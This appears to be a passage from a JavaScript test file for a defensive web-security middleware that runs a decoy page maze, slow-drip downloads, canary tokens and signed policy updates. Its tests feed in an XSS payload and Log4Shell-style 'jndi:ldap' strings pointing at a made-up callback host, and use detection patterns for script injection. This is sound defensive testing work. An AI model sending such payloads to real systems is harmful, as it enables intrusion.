  assert.equal(r.headers['content-security-policy'], "default-src 'none'");
  assert.equal(r.headers['x-content-type-options'], 'nosniff');
  assert.equal(r.headers['set-cookie'], undefined);
  assert.equal(r.headers.location, undefined);
  const head = exchange(s, { url: `${prefix}${html.token}`, method: 'HEAD' }).read();
  assert.equal(head.status, 200);
  assert.equal(head.body, '');
});

test('pages are text and links back into the pages: no script, no outside address, no redirect', () => {
  const hostile = { ...V.section, notice: '</p><script>alert(1)</script><img src=//x.example/a onerror=x> "\' & {{7*7}} ${x}' };
  for (const stack of ['node', 'python', 'go']) {
    const { s, t, prefix } = engine({}, { stack, section: hostile });
    s._quarantineIp(IP);
    for (let layer = 1; layer <= 4; layer++) {
      for (let cur = 0; cur < 8; cur++) {
        t.ms += 61_000;
        const d = get(s, `${prefix}${token(s, layer, cur)}`);
        assert.equal(d.status, 200);
        const b = d.body;
        if (d.contentType.startsWith('text/html') || d.contentType.startsWith('application/xml')) {
          // The notice is in the page as text: with it taken out, the fixed frame is all that is left of markup.
          const escaped = hostile.notice.replace(/[&<>"']/g, (c) => `&#${c.charCodeAt(0)};`);
          if (layer !== 2) assert.ok(b.includes(escaped), 'the notice, escaped');
          assert.ok(!/<script|<img|<iframe|<link|<object|<embed|<form|<style|onerror|javascript:|http-equiv|src=/i.test(b.split(escaped).join('')), b.slice(0, 300));
          assert.ok(!b.includes('<script>alert'));
          for (const m of b.matchAll(/(?:href|src|action)="([^"]*)"/g)) assert.ok(m[1].startsWith(prefix), `a link that leaves the pages: ${m[1]}`);
        }
        if (d.contentType.startsWith('application/json')) assert.equal(typeof JSON.parse(b), 'object');
        // Every address in a page is one of: a central address of the connected rule server, or a made-up internal name.
        const text = b.split(hostile.notice).join('').replace(/&#\d+;/g, '');
        for (const m of text.matchAll(/[a-z]+:\/\/[^\s"<]+/g)) {
          assert.ok(m[0].startsWith('https://rules.example/c/tr1_') || /^[a-z]+:\/\/[a-z]+:[a-z0-9]{4}_[0-9a-f]{32}@[a-z]+\.internal[:/]/.test(m[0]), m[0]);
        }
      }
    }
  }
  // The same for every page of the shared vectors.
  for (const p of V.expect.pages) if (p.body) assert.ok(!/<script|javascript:|http-equiv/i.test(p.body));
});

test('a slow download: one piece a second from a timer, the stated total, then the end', () => madeUpTimers(async (clock) => {
  const { s, prefix } = engine();
  s._quarantineIp(IP);
  const row = V.expect.pages.find((p) => p.stack === 'node' && p.stream && p.drip);
  const x = exchange(s, { url: `${prefix}${row.token}/made-up.bin` });
  assert.equal(x.passed(), false);
  assert.equal(s.stats().maze.active, 1);
  await tick();
  let r = x.read();
  assert.equal(r.status, 200);
  assert.equal(r.headers['content-type'], 'application/octet-stream');
  assert.equal(r.headers['content-disposition'], 'attachment; filename="Made-Up.bin"');
  assert.equal(r.headers['content-length'], undefined);
  assert.equal(r.bytes.length, 64, 'the first piece at once');
  for (let k = 2; k <= 4; k++) {
    clock.tick(999);
    await tick();
    assert.equal(x.read().bytes.length, 64 * (k - 1), 'nothing before the second is over');
    clock.tick(1);
    await tick();
    assert.equal(x.read().bytes.length, 64 * k);
  }
  r = x.read();
  assert.equal(r.bytes.length, row.drip.total);
  assert.equal(r.bytes.subarray(0, 70).toString('hex'), row.drip.head_hex);
  assert.equal(r.complete, true, 'the response is ended');
  assert.equal(x.res.writableEnded, true);
  assert.equal(s.stats().maze.active, 0);
  assert.equal(s._mz.drips.size, 0);
  assert.equal(s.stats().maze.bytes, row.drip.total);
  // HEAD: headers only, nothing held.
  const h = exchange(s, { url: `${prefix}${row.token}`, method: 'HEAD' });
  assert.equal(h.read().body, '');
  assert.equal(s.stats().maze.active, 0);
  assert.equal(clock.live(), 0, 'no timer is left');
}));

test('a slow download: as many at once as the limit says, and the count is released when one ends', () => madeUpTimers(async (clock) => {
  const { s, prefix } = engine(); // conc: 2 in the shared section
  s._quarantineIp(IP);
  const row = V.expect.pages.find((p) => p.stack === 'node' && p.stream && p.drip);
  const a = exchange(s, { url: `${prefix}${row.token}` });
  const b = exchange(s, { url: `${prefix}${row.token}` });
  assert.equal(s.stats().maze.active, 2);
  const c = exchange(s, { url: `${prefix}${row.token}` });
  await tick();
  assert.equal(c.read().status, 403, 'the third at once: the ordinary refusal');
  assert.equal(c.read().body, 'Forbidden');
  assert.equal(s.stats().maze.refusedCap, 1);
  // Pages that are not slow downloads are still answered.
  assert.equal(get(s, `${prefix}${token(s, 1, 0)}`).status, 200);
  for (let k = 0; k < 4; k++) { clock.tick(1000); await tick(); }
  assert.equal(a.read().complete && b.read().complete, true);
  assert.equal(s.stats().maze.active, 0);
  const d = exchange(s, { url: `${prefix}${row.token}` });
  await tick();
  assert.equal(d.read().status, 200);
  s.close();
  assert.equal(clock.live(), 0, 'no timer is left');
}));

test('a slow download: a connection that closes releases its timer at once; close() ends the rest', async () => {
  const { s, prefix } = engine();
  s._quarantineIp(IP);
  const row = V.expect.pages.find((p) => p.stack === 'node' && p.stream && p.drip);
  await countingTimers(async (timers) => {
    const before = timers();
    const a = exchange(s, { url: `${prefix}${row.token}` });
    const b = exchange(s, { url: `${prefix}${row.token}` });
    assert.equal(s.stats().maze.active, 2);
    assert.equal(timers(), before + 4, 'one timer for the next piece and one for the time limit, each');
    a.socket.destroy();
    await tick(); await tick();
    assert.equal(s.stats().maze.active, 1);
    assert.equal(timers(), before + 2);
    s.close();
    await tick();
    assert.equal(s.stats().maze.active, 0);
    assert.equal(s._mz.drips.size, 0);
    assert.equal(timers(), before, 'no timer is left');
    assert.equal(b.res.destroyed, true);
  });
});

test('a slow download: a client that does not read gets no more pieces, and is cut off after the time limit', () => madeUpTimers(async (clock) => {
  const { s, prefix } = engine();
  s._quarantineIp(IP);
  const row = V.expect.pages.find((p) => p.stack === 'node' && p.stream && p.drip);
  const x = exchange(s, { url: `${prefix}${row.token}`, hold: true });
  const sent = () => x.wire.reduce((n, b) => n + b.length, 0);
  await tick();
  const first = sent();
  assert.ok(first > 0);
  for (let k = 0; k < 3; k++) { clock.tick(1000); await tick(); }
  assert.equal(sent(), first, 'nothing more is handed to a connection that has not taken the last piece');
  assert.equal(s.stats().maze.active, 1);
  assert.ok(x.res.writableLength <= 1024, `and next to nothing waits in memory (${x.res.writableLength} bytes)`);
  clock.tick(3000);
  assert.equal(s.stats().maze.active, 0, 'cut off two seconds after the time limit');
  assert.equal(x.res.destroyed, true);
  assert.equal(clock.live(), 0, 'no timer is left');
}));

test('where a response cannot be written piece by piece, a link to a slow download gets an ordinary page', () => {
  const { s, prefix } = engine();
  s._quarantineIp(IP);
  const row = V.expect.pages.find((p) => p.stack === 'node' && p.stream && p.drip);
  const d = get(s, `${prefix}${row.token}`); // decideRequest(): the caller writes the response itself
  assert.equal(d.status, 200);
  assert.equal(d.drip, undefined);
  assert.ok(d.body.length > 20);
  assert.equal(V.expect.pages.find((p) => p.stack === 'node' && !p.stream && p.layer === 4 && p.cur === row.cur).body, d.body);
  // With the time for slow downloads set to 0 the middleware does the same.
  const { s: zero, prefix: p2 } = engine({}, { section: { ...V.section, limits: { drip_ms: 0 } } });
  zero._quarantineIp(IP);
  assert.equal(get(zero, `${p2}${row.token}`, IP, { _stream: true }).drip, undefined);
});

// ---- what is reported -----------------------------------------------------------------------------------------------

function ruleServer(opts = {}) {
  const srv = { doc: { version: 'v1' }, lists: 0, sent: [], usage: [], listHeaders: [] };
  const realFetch = globalThis.fetch;
  globalThis.fetch = async (url, init) => {
    const path = new URL(String(url)).pathname;
    if (path === '/v1/lists') {
      srv.lists++;
      srv.listHeaders.push({ ...init.headers });
      const body = JSON.stringify(srv.doc);
      return new Response(body, { status: 200, headers: { 'x-shield-resp-sig': crypto.createHmac('sha256', SECRET).update(`resp\n${init.headers['x-shield-nonce']}\n200\n${crypto.createHash('sha256').update(body).digest('hex')}`).digest('hex') } });
    }
    if (path === '/v1/events') srv.sent.push(JSON.parse(init.body));
    if (path === '/v1/usage') srv.usage.push(JSON.parse(init.body));
    return new Response(JSON.stringify({ ok: true }), { status: 200 });
  };
  const events = [];
  const s = new Shield({ seed: V.seed, url: V.url, keyId: 'sk_test_000000000000', secret: SECRET, onEvent: (e) => events.push(e), ...opts });
  s.close();
  srv.s = s;
  srv.events_ = events;
  srv.restore = () => { globalThis.fetch = realFetch; };
  return srv;
}
const settle = (ms = 15) => new Promise((r) => setTimeout(r, ms));
let rev = 10;
const policyDoc = (policy) => ({ version: `v${++rev}`, seq: 1000 + rev, ent: { plan: 'ultra', features: ['maze', 'chain'] }, policy: { rev, ...policy } });

test('a signed policy puts it in force and takes it away; an unsigned one never does', async () => {
  const h = ruleServer({ maze: 'on' });
  try {
    const { s } = h;
    s._mzWall = () => V.wall;
    await settle();
    assert.equal(h.listHeaders[0]['x-shield-caps'], 'p2;fleet1;maze1;chain1;usage1;td1');
    assert.equal(s.stats().maze.mode, 'off');
    h.doc = policyDoc({ maze: V.section, chain: V.chain });
    assert.equal(await s.refreshNow(), true);
    assert.deepEqual([s.stats().maze.mode, s.stats().maze.templates, s.stats().chain.active, s.stats().chain.suffixes], ['on', 18, true, 2]);
    assert.deepEqual(s.stats().cloud.policy.sections.sort(), ['chain', 'maze']);
    const link = enter(s, s._maze.prefix);
    assert.equal(get(s, link).status, 200);
    // A section that fails a check: off, and said so.
    h.doc = policyDoc({ maze: { ...V.section, words: ['Aa'] }, chain: V.chain });
    await s.refreshNow();
    assert.equal(s.stats().maze.mode, 'off');
    assert.deepEqual(s.stats().cloud.policy.rejected, { maze: 'bad_words' });
    assert.equal(get(s, link), s._forbidden);
    // Back, then withdrawn.
    h.doc = policyDoc({ maze: V.section });
    await s.refreshNow();
    assert.equal(s.stats().maze.mode, 'on');
    assert.equal(s.stats().chain.active, false);
    h.doc = policyDoc({});
    await s.refreshNow();
    assert.equal(s.stats().maze.mode, 'off');
    assert.equal(get(s, link), s._forbidden);
  } finally { h.restore(); }
  // Unsigned.
  const u = ruleServer({ maze: 'on' });
  const realFetch = globalThis.fetch;
  try {
    globalThis.fetch = async () => new Response(JSON.stringify(policyDoc({ maze: V.section })), { status: 200 });
    await u.s.refreshNow();
    assert.equal(u.s.stats().maze.mode, 'off');
  } finally { globalThis.fetch = realFetch; u.restore(); }
});

test('reports: a step per address in ten seconds with counts only; usage totals are whole numbers', async () => {
  const h = ruleServer({ maze: 'on' });
  try {
    const { s } = h;
    const t = { ms: 5000 };
    s._mzWall = () => V.wall;
    s._mzClock = () => t.ms;
    await settle();
    h.doc = policyDoc({ maze: V.section });
    await s.refreshNow();
    const prefix = s._maze.prefix;
    const link = enter(s, prefix);
    const bytes = walk(s, prefix, link, 4, t).reduce((n, d) => n + Buffer.byteLength(d.body), 0);
    await settle();
    const steps = h.sent.filter((e) => e.kind === 'maze_step');
    assert.equal(steps.length, 1, 'one report per address in ten seconds');
    assert.equal(steps[0].ip, IP);
    assert.deepEqual(Object.keys(steps[0].detail).sort(), ['b', 'layer', 'n', 'narrow', 'orig', 's', 'sid']);
    assert.equal(steps[0].detail.orig, V.expect.orig);
    assert.match(steps[0].detail.sid, /^[0-9a-f]{8}$/);
    assert.deepEqual([steps[0].detail.n, steps[0].detail.layer, steps[0].detail.s, steps[0].detail.narrow], [1, 1, 0, false]);
    // Nothing of a page, a path or a link is in what was sent.
    const all = JSON.stringify(h.sent.filter((e) => e.kind.startsWith('maze')));
    assert.ok(!all.includes(prefix) && !all.includes('NOTICE') && !all.includes(link.slice(prefix.length, prefix.length + 20)));
    assert.deepEqual(h.events_.filter((e) => e.type === 'maze_step').map((e) => [e.ip, e.layer, e.requests]), [[IP, 1, 1]]);
    // Usage.
    t.ms += 61_000;
    for (let i = 0; i < 40; i++) get(s, link);
    await s._usageFlush();
    const u = h.usage[h.usage.length - 1];
    assert.deepEqual(Object.keys(u.maze).sort(), ['bytes', 'refused_cap', 'served']);
    for (const k of Object.keys(u.maze)) assert.ok(Number.isInteger(u.maze[k]) && u.maze[k] >= 0, k);
    assert.equal(u.maze.served, 4 + 30, 'four pages, then the per-address limit of a minute');
    assert.equal(u.maze.refused_cap, 10);
    assert.ok(u.maze.bytes >= bytes);
    const reports = h.usage.length;
    get(s, '/ordinary', '45.9.9.1');
    await s._usageFlush();
    assert.equal(h.usage.length, reports + 1);
    assert.equal(h.usage[reports].maze, undefined, 'counted once');
    // Observe: the report says so.
    h.doc = policyDoc({ maze: { ...V.section, mode: 'observe' } });
    await s.refreshNow();
    s._quarantineIp(OTHER);
    get(s, `${prefix}${token(s, 2, 0, { ip: OTHER })}`, OTHER);
    await settle();
    const obs = h.sent.filter((e) => e.kind === 'maze_step' && e.ip === OTHER);
    assert.equal(obs.length, 1);
    assert.equal(obs[0].detail.mode, 'observe');
  } finally { h.restore(); }
});

test('reports: with the chain section, a returned canary says whom it was given to, on every worker', async () => {
  const h = ruleServer({});
  const worker = new Shield({ seed: V.seed }); // another process with the same seed, nothing in force
  try {
    const { s } = h;
    await settle();
    h.doc = policyDoc({ chain: V.chain });
    await s.refreshNow();
    assert.equal(s.stats().chain.active, true);
    // Second form: any engine with the seed reads the mark out of the canary.
    const c2 = s.mintCanary(IP, '/.env');
    assert.equal(c2, V.expect.canary.second.decoy);
    get(s, '/api/x', OTHER, { headers: { authorization: `Bearer ${c2}` } });
    await settle();
    let trip = h.sent.filter((e) => e.kind === 'canary_trip').pop();
    assert.equal(trip.ip, OTHER);
    assert.deepEqual([trip.detail.orig, trip.detail.kind], [V.expect.orig, 'decoy']);
    // First form, handed out by another worker: no table, no mark — and no guess.
    const c1 = worker.mintCanary(IP, '/.env');
    get(s, '/api/x', '45.9.0.1', { headers: { authorization: `Bearer ${c1}` } });
    await settle();
    trip = h.sent.filter((e) => e.kind === 'canary_trip').pop();
    assert.equal(trip.ip, '45.9.0.1');
    assert.equal(trip.detail.orig, undefined);
    assert.equal(trip.detail.kind, undefined);
    // A canary that replaced a value in a response.
    get(s, '/api/x', '45.9.0.2', { headers: { 'x-api-key': s.mintCanary(IP, 'dlp') } });
    await settle();
    trip = h.sent.filter((e) => e.kind === 'canary_trip').pop();
    assert.deepEqual([trip.detail.orig, trip.detail.kind], [V.expect.orig, 'dlp']);
    // A canary from a follow-up page.
    get(s, '/api/x', '45.9.0.3', { headers: { authorization: `Bearer ${V.expect.canary.second.maze}` } });
    await settle();
    trip = h.sent.filter((e) => e.kind === 'canary_trip').pop();
    assert.deepEqual([trip.detail.orig, trip.detail.kind], [V.expect.orig, 'maze']);
    // In a URL, sent by a tool: reported, nobody quarantined. Sent by a browser: not reported.
    const before = s.stats().quarantine.ips;
    get(s, '/api/x', '45.9.0.4', { query: `k=${c2}` });
    get(s, '/api/x', '45.9.0.5', { query: `k=${c2}`, headers: { 'sec-fetch-site': 'cross-site' } });
    get(s, '/api/x', '45.9.0.6', { headers: { cookie: `k=${c2}` } });
    await settle();
    const seen = h.sent.filter((e) => e.kind === 'canary_seen');
    assert.deepEqual(seen.map((e) => e.ip), ['45.9.0.4']);
    assert.deepEqual([seen[0].detail.orig, seen[0].detail.kind, seen[0].detail.where], [V.expect.orig, 'decoy', 'url']);
    assert.equal(s.stats().quarantine.ips, before);
    // The call-back host of an attack request, only where a rule acted.
    get(s, '/.env', '45.9.0.7', { query: 'x=${jndi:ldap://cb.zz-made-up.example/a}' });
    get(s, '/ordinary', '45.9.0.8', { query: 'x=${jndi:ldap://cb.zz-made-up.example/a}' });
    await settle();
    const hit = h.sent.filter((e) => e.kind === 'decoy_hit').pop();
    assert.deepEqual(hit.detail.cb, { h: 'cb.zz-made-up.example', k: 'jndi' });
    assert.equal(h.sent.filter((e) => e.ip === '45.9.0.8').length, 0, 'an ordinary request is not read for hosts');
    assert.equal(s.stats().chain.callbacks, 1);
  } finally { h.restore(); worker.close(); }
});

test('reports: without the chain section, or with chain switched off, nothing of it is sent and canaries keep the first form', async () => {
  for (const opts of [{}, { chain: 'off' }]) {
    const h = ruleServer(opts);
    try {
      const { s } = h;
      await settle();
      h.doc = opts.chain ? policyDoc({ chain: V.chain }) : policyDoc({});
      await s.refreshNow();
      assert.equal(s.stats().chain.active, false);
      assert.equal(h.listHeaders[0]['x-shield-caps'].includes('chain1'), !opts.chain);
      const c = s.mintCanary(IP, '/.env');
      assert.equal(c, V.expect.canary.first.decoy);
      get(s, '/api/x', OTHER, { headers: { authorization: `Bearer ${c}` } });
      get(s, '/api/x', '45.9.0.4', { query: `k=${c}` });
      get(s, '/.env', '45.9.0.7', { query: 'x=${jndi:ldap://cb.zz-made-up.example/a}' });
      await settle();
      for (const e of h.sent) { assert.equal(e.detail.orig, undefined); assert.equal(e.detail.cb, undefined); if (e.kind.startsWith('canary_')) assert.equal(e.detail.kind, undefined); }
      assert.equal(h.sent.filter((e) => e.kind === 'canary_seen').length, 0);
    } finally { h.restore(); }
  }
});

test('the call-back reader finds nothing in 10,000 ordinary requests', () => {
  const words = ['api', 'v1', 'users', 'orders', 'search', 'static', 'img', 'callback', 'oauth', 'login', 'docs', 'curl', 'wget', 'download', 'report', 'index.html', 'a.b-c.example.com', 'jndi', 'ldap'];
  const values = ['https://partner.example/hook?x=1', 'http://127.0.0.1:8080/', 'curl example.com', 'how to wget a file', 'a;b|c', 'x=${y}', '${HOME}', 'user@example.com', '//cdn.example.net/a.js', 'ldap://directory.example.org/dc=example', 'jndi:ldap', 'a&&b', '`code`', '$(document).ready', 'curl -X POST https://api.example.com/v1', 'wget%20https://example.org', 'redirect to https://example.com/;curl', 'oast.example', 'zz-oast.example.com'];
  let x = 12345;
  const rnd = (n) => { x = (Math.imul(x, 1103515245) + 12345) >>> 0; return (x >>> 8) % n; };
  let found = 0;
  for (let i = 0; i < 10_000; i++) {
    let path = '';
    for (let k = 0, n = 1 + rnd(4); k < n; k++) path += `/${words[rnd(words.length)]}`;
    const q = [];
    for (let k = 0, n = rnd(4); k < n; k++) q.push(`${['url', 'redirect_uri', 'q', 'next', 'cmd', 'callback', 'webhook'][rnd(7)]}=${rnd(2) ? encodeURIComponent(values[rnd(values.length)]) : values[rnd(values.length)]}`);
    const cb = callbackHost(path, q.join('&'), V.chain.oast);
    if (cb) { found++; assert.fail(`${path}?${q.join('&')} -> ${JSON.stringify(cb)}`); }
  }
  assert.equal(found, 0);
});

test('the call-back reader costs a bounded amount on a hostile request', () => {
  const big = `/${'${jndi:'.repeat(300)}`;
  const q = `${'.zz-oast.example'.repeat(250)};curl ${'curl '.repeat(400)}`;
  const cpuMs = () => { const u = process.cpuUsage(); return (u.user + u.system) / 1000; }; // processor time: a busy machine does not count
  const t0 = cpuMs();
  for (let i = 0; i < 200; i++) callbackHost(big, q, Array.from({ length: 64 }, (_, k) => `.zz${k}-oast.example`));
  assert.ok((cpuMs() - t0) / 200 < 5, 'under 5 ms a call on any machine (it is about 0.1 ms)');
});

test('no test in this file reached for the network', async () => {
  await new Promise((r) => setTimeout(r, 30));
  assert.equal(strayCalls, 0);
});
